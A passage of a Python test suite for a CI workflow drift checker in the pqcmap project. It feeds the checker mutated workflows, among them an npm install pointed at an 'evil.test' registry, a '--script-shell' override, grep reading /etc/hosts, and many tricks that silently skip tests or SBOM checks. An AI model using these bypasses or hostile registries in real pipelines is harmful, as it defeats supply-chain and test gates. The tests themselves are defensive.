        valid_cmd = (
            "cd site && npm ci --no-fund --no-audit && npm run build && npm run verify:dist"
        )
        # Banned alternative package managers & disallowed npm flags/subcommands/extra args
        bad_cmds = (
            ("npx astro build", "prohibited package manager 'npx'"),
            ("yarn install", "prohibited package manager 'yarn'"),
            ("pnpm install", "prohibited package manager 'pnpm'"),
            ("bun install", "prohibited package manager 'bun'"),
            ("npm --logs-dir /tmp ci", "prohibited npm flag '--logs-dir'"),
            ("npm --registry https://evil.test ci", "prohibited npm flag '--registry'"),
            ("npm --ignore-scripts ci", "prohibited npm flag '--ignore-scripts'"),
            ("npm --userconfig /tmp/rc ci", "prohibited npm flag '--userconfig'"),
            ("npm --script-shell /bin/sh ci", "prohibited npm flag '--script-shell'"),
            ("npm exec astro", "prohibited npm subcommand 'npm exec'"),
            ("npm link", "prohibited npm subcommand 'npm link'"),
            ("npm rebuild", "prohibited npm subcommand 'npm rebuild'"),
            ("npm dedupe", "prohibited npm subcommand 'npm dedupe'"),
            ("npm prune", "prohibited npm subcommand 'npm prune'"),
            ("npm run verify:dist -- --extra", "prohibited extra arguments"),
            ("npm run build --verbose", "prohibited extra arguments"),
            ("npm run dev", "prohibited npm run script 'dev'"),
        )
        for idx, (bad_cmd, expected_substr) in enumerate(bad_cmds):
            repo = _make_valid_repo(tmp_path / f"b01_bad_{idx}")
            wf_path = repo / ".github" / "workflows" / "ci.yml"
            orig = wf_path.read_text(encoding="utf-8")
            mutated = orig.replace(valid_cmd, f"{bad_cmd}\n          {valid_cmd}", 1)
            assert mutated != orig
            wf_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any(expected_substr in e for e in errs), (
                f"{bad_cmd!r}: expected {expected_substr!r}, got {errs}"
            )

        # Out-of-order ci -> build -> verify:dist
        for idx, bad_order in enumerate(
            (
                "cd site && npm run build && npm ci && npm run verify:dist",
                "cd site && npm ci && npm run verify:dist && npm run build",
            )
        ):
            repo = _make_valid_repo(tmp_path / f"b01_order_{idx}")
            wf_path = repo / ".github" / "workflows" / "ci.yml"
            orig = wf_path.read_text(encoding="utf-8")
            mutated = orig.replace(valid_cmd, bad_order, 1)
            assert mutated != orig
            wf_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("strictly in order" in e for e in errs), errs

        # docs-site-smoke hardening: permissions != {contents: read} & missing setup-node
        for wf_name in ("ci.yml", "release-rehearsal.yml"):
            repo_perm = _make_valid_repo(tmp_path / f"b01_perm_{wf_name}")
            wf_path = repo_perm / ".github" / "workflows" / wf_name
            orig = wf_path.read_text(encoding="utf-8")
            mutated = orig.replace(
                "  docs-site-smoke:\n"
                "    runs-on: ubuntu-latest\n"
                "    timeout-minutes: 15\n"
                "    permissions:\n"
                "      contents: read\n",
                "  docs-site-smoke:\n"
                "    runs-on: ubuntu-latest\n"
                "    timeout-minutes: 15\n"
                "    permissions:\n"
                "      contents: write\n",
                1,
            )
            assert mutated != orig
            wf_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo_perm)
            assert any("permissions must equal {'contents': 'read'}" in e for e in errs), errs

            repo_node = _make_valid_repo(tmp_path / f"b01_node_{wf_name}")
            wf_path = repo_node / ".github" / "workflows" / wf_name
            orig = wf_path.read_text(encoding="utf-8")
            node_block = (
                "      - name: Setup Node.js\n"
                "        uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce\n"
                "        with:\n"
                '          node-version: "24"\n'
            )
            assert node_block in orig
            wf_path.write_text(orig.replace(node_block, "", 1), encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo_node)
            assert any("missing SHA-pinned actions/setup-node" in e for e in errs), errs

    def test_b02_shell_creditability_and_exhaustive_go_test_if_else(
        self, tmp_path: pathlib.Path
    ) -> None:
        """B-02: reject while/until/if cond, &, post-exit, false &&, empty for, non-exhaustive."""
        orig_go_block = (
            '          if [ "$RUNNER_OS_NAME" = "Windows" ]; then\n'
            "            go test -count=1 -p 4 -timeout 10m ./...\n"
            "          else\n"
            "            go test -count=1 -race -p 4 -timeout 10m ./...\n"
            "          fi"
        )
        bad_go_blocks = (
            "          while go test -count=1 -p 4 -timeout 10m ./...; do break; done",
            "          until go test -count=1 -p 4 -timeout 10m ./...; do break; done",
            "          go test -count=1 -p 4 -timeout 10m ./... &",
            "          exit 0\n          go test -count=1 -p 4 -timeout 10m ./...",
            "          exec true\n          go test -count=1 -p 4 -timeout 10m ./...",
            "          false && go test -count=1 -p 4 -timeout 10m ./...",
            "          [ 1 = 2 ] && go test -count=1 -p 4 -timeout 10m ./...",
            (
                '          if [ "$RUNNER_OS_NAME" = "Windows" ]; then\n'
                "            go test -count=1 -p 4 -timeout 10m ./...\n"
                "          fi"
            ),
            (
                '          if [ "$RUNNER_OS_NAME" = "Windows" ]; then\n'
                "            go test -count=1 -p 4 -timeout 10m ./...\n"
                "          else\n"
                "            if false; then go test -count=1 -race -p 4 -timeout 10m ./...; fi\n"
                "          fi"
            ),
        )
        for idx, bad_block in enumerate(bad_go_blocks):
            repo = _make_valid_repo(tmp_path / f"b02_go_{idx}")
            wf_path = repo / ".github" / "workflows" / "release.yml"
            orig = wf_path.read_text(encoding="utf-8")
            assert orig_go_block in orig
            wf_path.write_text(orig.replace(orig_go_block, bad_block, 1), encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("missing unconditional" in e for e in errs), (
                f"block #{idx} ({bad_block!r}): expected creditability error, got {errs}"
            )

        # Empty for-loop chmod/tar must not be credited; non-empty static for-loop must pass
        repo_empty = _make_valid_repo(tmp_path / "b02_empty_for")
        wf_path = repo_empty / ".github" / "workflows" / "release.yml"
        orig = wf_path.read_text(encoding="utf-8")
        chmod_chunk = (
            '          chmod 0755 "$stage/pqcmap"\n'
            '          chmod 0644 "$stage/LICENSE" "$stage/README.md"\n'
        )
        tar_only_chunk = (
            '          tar --owner=0 --group=0 --numeric-owner -C "$stage" -czf \\\n'
            '            "release-assets/pqcmap-${VERSION}-linux-amd64.tar.gz" \\\n'
            "            pqcmap LICENSE README.md"
        )
        tar_chunk = chmod_chunk + tar_only_chunk
        assert tar_chunk in orig
        empty_for_all = (
            "          for target in; do\n"
            + textwrap.indent(tar_chunk, "  ")
            + "\n          done"
        )
        wf_path.write_text(orig.replace(tar_chunk, empty_for_all, 1), encoding="utf-8")
        errs_all = _drift_mod.check_workflows(repo_root=repo_empty)
        assert any("preceded by explicit" in e for e in errs_all), errs_all

        repo_empty_tar = _make_valid_repo(tmp_path / "b02_empty_for_tar")
        wf_path = repo_empty_tar / ".github" / "workflows" / "release.yml"
        empty_for_tar = (
            chmod_chunk
            + "          for target in; do\n"
            + textwrap.indent(tar_only_chunk, "  ")
            + "\n          done"
        )
        wf_path.write_text(orig.replace(tar_chunk, empty_for_tar, 1), encoding="utf-8")
        errs_tar = _drift_mod.check_workflows(repo_root=repo_empty_tar)
        assert any("missing normalized release tarball" in e for e in errs_tar), errs_tar

        repo_nonempty = _make_valid_repo(tmp_path / "b02_nonempty_for")
        wf_path = repo_nonempty / ".github" / "workflows" / "release.yml"
        nonempty_for_chunk = (
            "          for target in linux-amd64 darwin-arm64; do\n"
            + textwrap.indent(tar_chunk, "  ")
            + "\n          done"
        )
        wf_path.write_text(orig.replace(tar_chunk, nonempty_for_chunk, 1), encoding="utf-8")
        assert _drift_mod.check_workflows(repo_root=repo_nonempty) == []

    def test_b03_go_test_post_pkg_timeout_bounds_and_macos14_matrix(
        self, tmp_path: pathlib.Path
    ) -> None:
        """B-03: post-pkg flags, -test.timeout bounds, -args override, macos-14 matrix."""
        bad_go_cmds = (
            ("go test -count=1 ./... -p 4 -timeout 10m", "-p 4"),
            ("go test -count=1 -p 4 -timeout 10m ./... -timeout 0", "bounded '-timeout'"),
            ("go test -count=1 -p 4 -timeout 10m ./... -test.timeout 0", "bounded '-timeout'"),
            ("go test -count=1 -p 4 -test.timeout=999h ./...", "bounded '-timeout'"),
            ("go test -count=1 -p 4 -timeout 61m ./...", "bounded '-timeout'"),
            (
                "go test -count=1 -p 4 -timeout 10m ./... -args -test.timeout 0",
                "bounded '-timeout'",
            ),
        )
        for idx, (bad_cmd, expected_substr) in enumerate(bad_go_cmds):
            repo = _make_valid_repo(tmp_path / f"b03_flag_{idx}")
            wf_path = repo / ".github" / "workflows" / "ci.yml"
            orig = wf_path.read_text(encoding="utf-8")
            mutated = orig.replace("go test -count=1 -p 4 -timeout 10m ./...", bad_cmd, 1)
            assert mutated != orig
            wf_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any(expected_substr in e for e in errs), (
                f"{bad_cmd!r}: expected {expected_substr!r}, got {errs}"
            )

        # Go test matrix regression to retired macos-14 or dropped OS
        for wf_name in ("ci.yml", "release-rehearsal.yml", "release.yml"):
            repo_m = _make_valid_repo(tmp_path / f"b03_go_mat_{wf_name}")
            wf_path = repo_m / ".github" / "workflows" / wf_name
            orig = wf_path.read_text(encoding="utf-8")
            mutated = orig.replace(
                "os: [ubuntu-latest, windows-latest]",
                "os: [ubuntu-latest, macos-14, windows-latest]",
                1,
            )
            assert mutated != orig
            wf_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo_m)
            assert any("strategy.matrix.os must equal" in e for e in errs), errs

        # Smoke test matrix regression to retired macos-14 or dropped OS
        for wf_name in ("release-rehearsal.yml", "release.yml"):
            repo_s = _make_valid_repo(tmp_path / f"b03_smoke_mat_{wf_name}")
            wf_path = repo_s / ".github" / "workflows" / wf_name
            orig = wf_path.read_text(encoding="utf-8")
            mutated = orig.replace(
                "          - os: windows-latest\n", "          - os: macos-14\n", 1
            )
            assert mutated != orig
            wf_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo_s)
            assert any("strategy.matrix.include os set must equal" in e for e in errs), errs


class TestPhase2Round1B04B05B06:
    """Round 1 Phase 2: B-04 grep allowlist/LHS, B-05 SBOM AST/tar/zip, B-06 shellcheck/CLI."""

    def test_b04_smoke_grep_closed_allowlist_and_lhs_binary(
        self, tmp_path: pathlib.Path
    ) -> None:
        """B-04: closed grep flags (-f/-i/-v/extra operands rejected) & extracted binary LHS."""
        orig_line = '"./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION} "'
        bad_lines = (
            '"./extracted/$BIN_NAME" version | grep -Fq -f /dev/null "pqcmap ${VERSION} "',
            '"./extracted/$BIN_NAME" version | grep -Fqi "pqcmap ${VERSION} "',
            '"./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION} " /etc/hosts',
            '"./extracted/$BIN_NAME" version | grep -Fq -e "pqcmap ${VERSION} " /etc/hosts',
            'echo "pqcmap ${VERSION} " version | grep -Fq "pqcmap ${VERSION} "',
            '/bin/true version | grep -Fq "pqcmap ${VERSION} "',
        )
        for idx, bad_line in enumerate(bad_lines):
            repo = _make_valid_repo(tmp_path / f"b04_{idx}")
            wf_path = repo / ".github" / "workflows" / "release.yml"
            orig = wf_path.read_text(encoding="utf-8")
            assert orig_line in orig
            wf_path.write_text(orig.replace(orig_line, bad_line, 1), encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("version smoke check" in e for e in errs), (
                f"{bad_line!r}: expected smoke version check error, got {errs}"
            )

    def test_b05_sbom_ast_scope_tar_invalidation_mode_and_zip_x(
        self, tmp_path: pathlib.Path
    ) -> None:
        """B-05: SBOM executed-scope AST, tar chmod invalidation/--mode/-C, and zip -X."""
        # 1. SBOM Python AST scope bypasses
        bad_sbom_scripts = (
            # Uncalled function definition
            (
                "import json, pathlib\n"
                "def _unused():\n"
                '    cdx = json.loads(pathlib.Path("a.cdx.json").read_text())\n'
                '    spdx = json.loads(pathlib.Path("a.spdx.json").read_text())\n'
                '    if cdx.get("bomFormat") != "CycloneDX" or not cdx.get("components"):\n'
                '        raise SystemExit("bad")\n'
                '    if not spdx.get("spdxVersion") or not spdx.get("packages"):\n'
                '        raise SystemExit("bad")\n'
            ),
            # Swallowed SystemExit in try/except
            (
                "import json, pathlib\n"
                "try:\n"
                '    cdx = json.loads(pathlib.Path("a.cdx.json").read_text())\n'
                '    spdx = json.loads(pathlib.Path("a.spdx.json").read_text())\n'
                '    if cdx.get("bomFormat") != "CycloneDX" or not cdx.get("components"):\n'
                '        raise SystemExit("bad")\n'
                '    if not spdx.get("spdxVersion") or not spdx.get("packages"):\n'
                '        raise SystemExit("bad")\n'
                "except SystemExit:\n"
                "    pass\n"
            ),
            # Truthy constant with else_fails (if True or ...: pass else: raise)
            (
                "import json, pathlib\n"
                'cdx = json.loads(pathlib.Path("a.cdx.json").read_text())\n'
                'spdx = json.loads(pathlib.Path("a.spdx.json").read_text())\n'
                'if True or (cdx.get("bomFormat") == "CycloneDX" and cdx.get("components")):\n'
                "    pass\n"
                "else:\n"
                '    raise SystemExit("bad")\n'
                'if not False or (spdx.get("spdxVersion") and spdx.get("packages")):\n'
                "    pass\n"
                "else:\n"
                '    raise SystemExit("bad")\n'
            ),
            # Only 1 json.loads call instead of >= 2
            (
                "import json, pathlib\n"
                'cdx = json.loads(pathlib.Path("a.cdx.json").read_text())\n'
                'spdx = {"ref": "a.spdx.json"}\n'
                'if cdx.get("bomFormat") != "CycloneDX" or not cdx.get("components"):\n'
                '    raise SystemExit("bad")\n'
                'if not spdx.get("spdxVersion") or not spdx.get("packages"):\n'
                '    raise SystemExit("bad")\n'
            ),
        )
        for idx, py_src in enumerate(bad_sbom_scripts):
            assert not _drift_mod._is_valid_sbom_python_ast(py_src), (
                f"SBOM AST unexpectedly accepted bypass #{idx}"
            )

        # 2. Attached -C/tmp/cache extract tar must NOT be misclassified as tar -c
        is_c, _, _, _, _, _ = _drift_mod._parse_tar_creation_flags(
            ["-xzf", "archive.tar.gz", "-C/tmp/cache"]
        )
        assert is_c is False

        # 3. Tarball chmod invalidation, --mode rejection, latch reset, and zip -X
        tar_line = (
            '          tar --owner=0 --group=0 --numeric-owner -C "$stage" -czf \\\n'
            '            "release-assets/pqcmap-${VERSION}-linux-amd64.tar.gz" \\\n'
            "            pqcmap LICENSE README.md"
        )
        tar_mutations = (
            (
                tar_line,
                '          chmod 0600 "$stage/pqcmap"\n' + tar_line,
                "preceded by explicit",
            ),
            (
                tar_line,
                '          cp LICENSE "$stage/"\n' + tar_line,
                "preceded by explicit",
            ),
            (
                tar_line,
                tar_line.replace("--numeric-owner", "--numeric-owner --mode=0600"),
                "must not override staged permissions with '--mode'",
            ),
            (
                tar_line,
                tar_line + "\n" + tar_line,
                "preceded by explicit",
            ),
            (
                "zip -q -r -X",
                "zip -q -r",
                "release zip creation must pass '-X'",
            ),
        )
        for idx, (old, new, expected_substr) in enumerate(tar_mutations):
            repo = _make_valid_repo(tmp_path / f"b05_tar_{idx}")
            wf_path = repo / ".github" / "workflows" / "release.yml"
            orig = wf_path.read_text(encoding="utf-8")
            assert old in orig
            wf_path.write_text(orig.replace(old, new, 1), encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any(expected_substr in e for e in errs), (
                f"tar mutation #{idx}: expected {expected_substr!r}, got {errs}"
            )

    def test_b06_shellcheck_glob_and_expected_tag_cli(
        self, tmp_path: pathlib.Path
    ) -> None:
        """B-06: shellcheck rejects legacy single-file paths; CLI accepts --expected-tag."""
        for wf_name in ("ci.yml", "release-rehearsal.yml", "release.yml"):
            repo = _make_valid_repo(tmp_path / f"b06_sc_{wf_name}")
            wf_path = repo / ".github" / "workflows" / wf_name
            wf_path.write_text(
                wf_path.read_text(encoding="utf-8")
                + (
                    "      - name: Legacy ShellCheck\n"
                    "        shell: bash\n"
                    "        run: >-\n"
                    "          shellcheck -s bash scripts/run-pqcmap-lab.sh"
                    " docs/demo/demo-env.sh\n"
                ),
                encoding="utf-8",
            )
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("docs/demo/*.sh" in e for e in errs), errs
            assert any("scripts/*.sh" in e for e in errs), errs

        repo_cli = _make_valid_repo(tmp_path / "b06_cli")
        rc_ok = _drift_mod.main(
            ["--repo-root", str(repo_cli), "--expected-tag", f"v{SYNTH_VERSION}"]
        )
        assert rc_ok == 0
        rc_bad = _drift_mod.main(["--repo-root", str(repo_cli), "--expected-tag", "v9.9.9"])
        assert rc_bad == 1


class TestPhase2Round2R2B01ThroughR2B04:
    """R2B-01..R2B-04: continue-on-error/if, control flow, SBOM CLI/AST, go test allowlist."""

    def test_r2b01_continue_on_error_step_and_job_if_and_set_plus_e(
        self, tmp_path: pathlib.Path
    ) -> None:
        """R2B-01: reject continue-on-error, step/job if bypasses, and set +e variants."""
        repo = _make_valid_repo(tmp_path / "r2b01")
        ci_path = repo / ".github" / "workflows" / "ci.yml"
        rel_path = repo / ".github" / "workflows" / "release.yml"
        ci_orig = ci_path.read_text(encoding="utf-8")
        rel_orig = rel_path.read_text(encoding="utf-8")

        # 1. Job-level continue-on-error on go-test-matrix
        for val in ("true", "'true'", "${{ true }}"):
            mutated = ci_orig.replace(
                "  go-test-matrix:",
                f"  go-test-matrix:\n    continue-on-error: {val}",
                1,
            )
            ci_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("continue-on-error:" in e for e in errs), (
                f"Expected continue-on-error rejection for {val!r}, got {errs}"
            )
            ci_path.write_text(ci_orig, encoding="utf-8")

        # 2. Step-level continue-on-error on "Run Go tests"
        for val in ("true", "'true'"):
            mutated = ci_orig.replace(
                "      - name: Run Go tests",
                f"      - name: Run Go tests\n        continue-on-error: {val}",
                1,
            )
            ci_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("continue-on-error:" in e for e in errs), (
                f"Expected step continue-on-error rejection for {val!r}, got {errs}"
            )
            ci_path.write_text(ci_orig, encoding="utf-8")

        # 3. Step-level if: always() on required gate steps in ci.yml
        for step_name in ("Run Go tests", "Build docs", "Verify non-empty SBOMs", "ShellCheck"):
            mutated = ci_orig.replace(
                f"      - name: {step_name}",
                f"      - name: {step_name}\n        if: always()",
                1,
            )
            ci_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("prohibited step-level 'if:'" in e for e in errs), (
                f"Expected prohibited step-level 'if:' for {step_name!r}, got {errs}"
            )
            ci_path.write_text(ci_orig, encoding="utf-8")

        # 4. Unauthorized job-level if: on required jobs
        for wf_path_obj, job_id, if_expr in [
            (ci_path, "go-test-matrix", "false"),
            (rel_path, "validation-gate", "false"),
            (rel_path, "test-go", "always()"),
        ]:
            orig_content = wf_path_obj.read_text(encoding="utf-8")
            mutated = orig_content.replace(
                f"  {job_id}:",
                f"  {job_id}:\n    if: {if_expr}",
                1,
            )
            wf_path_obj.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("unauthorized job-level 'if:" in e for e in errs), (
                f"Expected unauthorized job-level 'if:' for {job_id!r}, got {errs}"
            )
            wf_path_obj.write_text(orig_content, encoding="utf-8")

        # 5. release.yml test-go with exact allowed tag gate must pass
        mutated = rel_orig.replace(
            "  test-go:",
            "  test-go:\n    if: startsWith(github.ref, 'refs/tags/v')",
            1,
        )
        rel_path.write_text(mutated, encoding="utf-8")
        assert _drift_mod.check_workflows(repo_root=repo) == []
        rel_path.write_text(rel_orig, encoding="utf-8")

        # 6. _audit_run_script rejects set +e/+o errexit/+o pipefail variants
        for cmd in (
            "set +e",
            "set +o errexit",
            "set +o pipefail",
            "set +euo",
            "set -u +e",
            "set +oo nounset errexit",
        ):
            errs = _drift_mod._audit_run_script("wf.yml", "j", "s", cmd)
            assert any("prohibited 'set" in e for e in errs), (
                f"Expected rejection for {cmd!r}, got {errs}"
            )
        assert _drift_mod._audit_run_script("wf.yml", "j", "s", "set -euo pipefail") == []

    def test_r2b02_closed_and_lhs_pure_if_cond_terminators_and_for_glob(
        self, tmp_path: pathlib.Path
    ) -> None:
        """R2B-02: closed && LHS allowlist, pure if conds, terminators, and for globs."""
        repo = _make_valid_repo(tmp_path / "r2b02")
        ci_path = repo / ".github" / "workflows" / "ci.yml"
        rel_path = repo / ".github" / "workflows" / "release.yml"
        ci_orig = ci_path.read_text(encoding="utf-8")
        rel_orig = rel_path.read_text(encoding="utf-8")

        orig_go_block = (
            '          if [ "$RUNNER_OS_NAME" = "Windows" ]; then\n'
            "            go test -count=1 -p 4 -timeout 10m ./...\n"
            "          else\n"
            "            go test -count=1 -race -p 4 -timeout 10m ./...\n"
            "          fi"
        )
        assert orig_go_block in ci_orig

        go_bypasses = (
            (
                "a",
                (
                    "          grep -q nope /dev/null && "
                    "go test -count=1 -p 4 -timeout 10m ./... ; true"
                ),
            ),
            (
                "b",
                "          if exit 0; then\n"
                "            go test -count=1 -p 4 -timeout 10m ./...\n"
                "          else\n"
                "            go test -count=1 -p 4 -timeout 10m ./...\n"
                "          fi",
            ),
            (
                "c",
                "          true && exit 0\n"
                "          go test -count=1 -p 4 -timeout 10m ./...",
            ),
            (
                "d",
                "          true && { exit 0; }\n"
                "          go test -count=1 -p 4 -timeout 10m ./...",
            ),
        )
        for label, replacement in go_bypasses:
            ci_path.write_text(ci_orig.replace(orig_go_block, replacement, 1), encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("missing unconditional" in e for e in errs), (
                f"Bypass ({label}) was not rejected: {errs}"
            )
            ci_path.write_text(ci_orig, encoding="utf-8")

        orig_tar_block = (
            '          chmod 0755 "$stage/pqcmap"\n'
            '          chmod 0644 "$stage/LICENSE" "$stage/README.md"\n'
            '          tar --owner=0 --group=0 --numeric-owner -C "$stage" -czf \\\n'
            '            "release-assets/pqcmap-${VERSION}-linux-amd64.tar.gz" \\\n'
            "            pqcmap LICENSE README.md"
        )
        assert orig_tar_block in rel_orig

        for label, loop_hdr, prefix_stmt in (
            ("e-break", "for t in linux-amd64; do", "            break\n"),
            ("f-continue", "for t in linux-amd64; do", "            continue\n"),
            ("g-glob", "for t in [a-z]; do", ""),
        ):
            # Case 1: chmod + tar inside dead/glob loop -> chmod not credited, fails closed
            loop_block = (
                f"          {loop_hdr}\n"
                f"{prefix_stmt}"
                '            chmod 0755 "$stage/pqcmap"\n'
                '            chmod 0644 "$stage/LICENSE" "$stage/README.md"\n'
                '            tar --owner=0 --group=0 --numeric-owner -C "$stage" -czf \\\n'
                '              "release-assets/pqcmap-${VERSION}-${t}.tar.gz" \\\n'
                "              pqcmap LICENSE README.md\n"
                "          done"
            )
            rel_path.write_text(rel_orig.replace(orig_tar_block, loop_block, 1), encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("preceded by explicit" in e for e in errs), (
                f"Loop bypass ({label}) was not rejected: {errs}"
            )
            # Case 2: valid chmod before loop, tar inside dead/glob loop -> tar not credited
            loop_tar_only = (
                '          chmod 0755 "$stage/pqcmap"\n'
                '          chmod 0644 "$stage/LICENSE" "$stage/README.md"\n'
                f"          {loop_hdr}\n"
                f"{prefix_stmt}"
                '            tar --owner=0 --group=0 --numeric-owner -C "$stage" -czf \\\n'
                '              "release-assets/pqcmap-${VERSION}-${t}.tar.gz" \\\n'
                "              pqcmap LICENSE README.md\n"
                "          done"
            )
            rel_path.write_text(
                rel_orig.replace(orig_tar_block, loop_tar_only, 1), encoding="utf-8"
            )
            errs2 = _drift_mod.check_workflows(repo_root=repo)
            assert any("missing normalized release tarball" in e for e in errs2), (
                f"Loop tar bypass ({label}) was not rejected: {errs2}"
            )
            rel_path.write_text(rel_orig, encoding="utf-8")

        # (h) ls /nonexistent && python3 - <<'PY' -> rejected (missing SBOM validation)
        mutated_h = ci_orig.replace(
            "          python3 - <<'PY'",
            "          ls /nonexistent && python3 - <<'PY'",
            1,
        )
        ci_path.write_text(mutated_h, encoding="utf-8")
        errs = _drift_mod.check_workflows(repo_root=repo)
        assert any("missing fail-closed" in e for e in errs), (
            f"Expected SBOM validation error for (h), got {errs}"
        )
        ci_path.write_text(ci_orig, encoding="utf-8")

    def test_r2b03_python_cli_allowlist_last_stdin_and_sbom_ast_scope(
        self, tmp_path: pathlib.Path
    ) -> None:
        """R2B-03: reject disallowed python3 CLI flags, stdin overrides, and SBOM AST bypasses."""
        repo = _make_valid_repo(tmp_path / "r2b03")
        ci_path = repo / ".github" / "workflows" / "ci.yml"
        ci_orig = ci_path.read_text(encoding="utf-8")

        bad_py_cli = (
            "python3 -V - <<'PY'",
            "python3 -h - <<'PY'",
            "python3 -m json.tool - <<'PY'",
            "python3 -Bcpass - <<'PY'",
            "python3 - <<'PY' </dev/null",
            'python3 - <<\'PY\' <<< ""',
        )
        for bad_cmd in bad_py_cli:
            mutated = ci_orig.replace("          python3 - <<'PY'", f"          {bad_cmd}", 1)
            ci_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("missing fail-closed" in e for e in errs), (
                f"Expected SBOM validation error for bad CLI {bad_cmd!r}, got {errs}"
            )

        mutated_good = ci_orig.replace(
            "          python3 - <<'PY'",
            "          python3 -I -u - <<'PY'",
            1,
        )
        ci_path.write_text(mutated_good, encoding="utf-8")
        assert _drift_mod.check_workflows(repo_root=repo) == []
        ci_path.write_text(ci_orig, encoding="utf-8")

        load_lines = (
            "import json, pathlib, sys\n"
            "cdx = json.loads(pathlib.Path('a.cdx.json').read_text())\n"
            "spdx = json.loads(pathlib.Path('a.spdx.json').read_text())\n"
        )
        good_checks = (
            "if cdx.get('bomFormat') != 'CycloneDX' or not cdx.get('components'):\n"
            "    raise SystemExit('bad')\n"
            "if not spdx.get('spdxVersion') or not spdx.get('packages'):\n"
            "    raise SystemExit('bad')\n"
        )
        bad_sbom_scripts = (
            # (a) top-level sys.exit(0) before checks
            "import sys\nsys.exit(0)\n" + load_lines + good_checks,
            # (b) try/finally wrapping checks
            "import json, pathlib, sys\ntry:\n"
            "  cdx = json.loads(pathlib.Path('a.cdx.json').read_text())\n"
            "  spdx = json.loads(pathlib.Path('a.spdx.json').read_text())\n"
            "  if cdx.get('bomFormat') != 'CycloneDX' or not cdx.get('components'):\n"
            "    raise SystemExit('bad')\n"
            "  if not spdx.get('spdxVersion') or not spdx.get('packages'):\n"
            "    raise SystemExit('bad')\n"
            "finally:\n  sys.exit(0)\n",
            # (c) except aliased BaseException
            "import json, pathlib, sys\nB = BaseException\ntry:\n"
            "  cdx = json.loads(pathlib.Path('a.cdx.json').read_text())\n"
            "  spdx = json.loads(pathlib.Path('a.spdx.json').read_text())\n"
            "  if cdx.get('bomFormat') != 'CycloneDX' or not cdx.get('components'):\n"
            "    raise SystemExit('bad')\n"
            "  if not spdx.get('spdxVersion') or not spdx.get('packages'):\n"
            "    raise SystemExit('bad')\n"
            "except B:\n  pass\n",
            # (d) if 1 == 2: wrapping checks
            "import json, pathlib\nif 1 == 2:\n"
            "  cdx = json.loads(pathlib.Path('a.cdx.json').read_text())\n"
            "  spdx = json.loads(pathlib.Path('a.spdx.json').read_text())\n"
            "  if cdx.get('bomFormat') != 'CycloneDX' or not cdx.get('components'):\n"
            "    raise SystemExit('bad')\n"
            "  if not spdx.get('spdxVersion') or not spdx.get('packages'):\n"
            "    raise SystemExit('bad')\n",
            # (e) if {} and (...): raise SystemExit
            load_lines
            + "if {} and (cdx.get('bomFormat') != 'CycloneDX' or not cdx.get('components')):\n"
            "    raise SystemExit('bad')\n"
            "if not spdx.get('spdxVersion') or not spdx.get('packages'):\n"
            "    raise SystemExit('bad')\n",
            # (f) sys.exit(0); raise SystemExit inside if body
            load_lines
            + "if cdx.get('bomFormat') != 'CycloneDX' or not cdx.get('components'):\n"
            "    sys.exit(0)\n"
            "    raise SystemExit('bad')\n"
            "if not spdx.get('spdxVersion') or not spdx.get('packages'):\n"
            "    raise SystemExit('bad')\n",
            # (g1) computed SystemExit(0 + 0)
            load_lines
            + "if cdx.get('bomFormat') != 'CycloneDX' or not cdx.get('components'):\n"
            "    raise SystemExit(0 + 0)\n"
            "if not spdx.get('spdxVersion') or not spdx.get('packages'):\n"
            "    raise SystemExit('bad')\n",
            # (g2) variable sys.exit(code)
            load_lines
            + "code = 1\n"
            "if cdx.get('bomFormat') != 'CycloneDX' or not cdx.get('components'):\n"
            "    sys.exit(code)\n"
            "if not spdx.get('spdxVersion') or not spdx.get('packages'):\n"
            "    raise SystemExit('bad')\n",
            # (h) dummy json.loads('{}') not bound to .cdx.json/.spdx.json
            "import json\ncdx = json.loads('{}')\nspdx = json.loads('{}')\n" + good_checks,
            # (i) shadowing json = object()
            "import json, pathlib\njson = object()\n" + load_lines + good_checks,
        )
        for idx, py_src in enumerate(bad_sbom_scripts):
            assert not _drift_mod._is_valid_sbom_python_ast(py_src), (
                f"SBOM AST unexpectedly accepted bypass #{idx}"
            )

    def test_r2b04_go_test_closed_allowlist_post_pkg_p_goflags_and_matrix(
        self, tmp_path: pathlib.Path
    ) -> None:
        """R2B-04: reject disallowed go test flags, GOFLAGS env, and matrix/runs-on bypasses."""
        repo = _make_valid_repo(tmp_path / "r2b04")
        ci_path = repo / ".github" / "workflows" / "ci.yml"
        rel_path = repo / ".github" / "workflows" / "release.yml"
        ci_orig = ci_path.read_text(encoding="utf-8")
        rel_orig = rel_path.read_text(encoding="utf-8")

        for flag in (
            "-cpuprofile=cpu.out",
            "-memprofile=mem.out",
            "-toolexec=true",
            "-C=/tmp",
            "-overlay=ov.json",
            "-vet=off",
            "-short",
            "-run=^$",
        ):
            _, _, disallowed, bad_flag = _drift_mod._parse_go_test_flags([flag])
            assert disallowed, f"Expected disallowed for {flag!r}, got bad_flag={bad_flag!r}"

